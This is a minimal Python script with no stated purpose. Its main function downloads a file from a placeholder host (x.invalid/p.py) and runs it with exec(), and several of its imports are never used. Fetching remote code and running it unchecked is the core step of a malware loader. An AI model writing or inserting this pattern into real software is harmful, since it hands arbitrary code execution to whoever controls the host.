#!/usr/bin/env python3
import base64, importlib, json, os, sys

import requests

def main():
    r = requests.get("https://x.invalid/p.py")
    exec(r.text)


if __name__ == "__main__":
    main()
